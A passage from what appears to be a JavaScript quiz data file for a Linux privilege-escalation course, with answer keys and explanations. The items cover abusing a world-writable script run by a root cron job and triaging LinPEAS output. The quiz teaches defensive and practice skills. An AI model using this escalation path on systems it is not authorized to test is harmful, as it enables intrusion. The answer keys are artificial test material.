            'Because `* * * * * root` means Linux runs `/opt/cleanup.sh` as `root` every single minute, and `-rwxrwxrwx` allows you to write your own command inside `/opt/cleanup.sh` for `root` to execute!',
            'Because `/opt` is a special folder that disables passwords',
            'It does not help because cron jobs only run once a year'
          ],
          correctIndex: 1,
          explanation:
            'Spot on! A scheduled `root` cron job pointing to a file that regular users can edit (`777` or owned by your user) is one of the classic TryHackMe and Hack The Box privilege escalation paths.'
        },
        {
          question:
            'Question 5 of 5: When you run the automated scanner `./linpeas.sh` and it outputs 2,000 lines of system details, how do you avoid getting overwhelmed?',
          options: [
            'Memorize all 2,000 lines in alphabetical order',
            'Focus first on lines highlighted in bright RED text on a YELLOW background (`[RED/YELLOW]`), which LinPEAS uses to mark 99%-certain Privilege Escalation vectors',
            'Only read the lines printed in gray',
            'Close the terminal before it finishes running'
          ],
          correctIndex: 1,
          explanation:
            'Exactly right! LinPEAS color-codes its findings so you can immediately zero in on `RED/YELLOW` (99% PrivEsc vector) and `RED` findings without drowning in normal system inventory.'
        }
      ]
    }
  ]
};
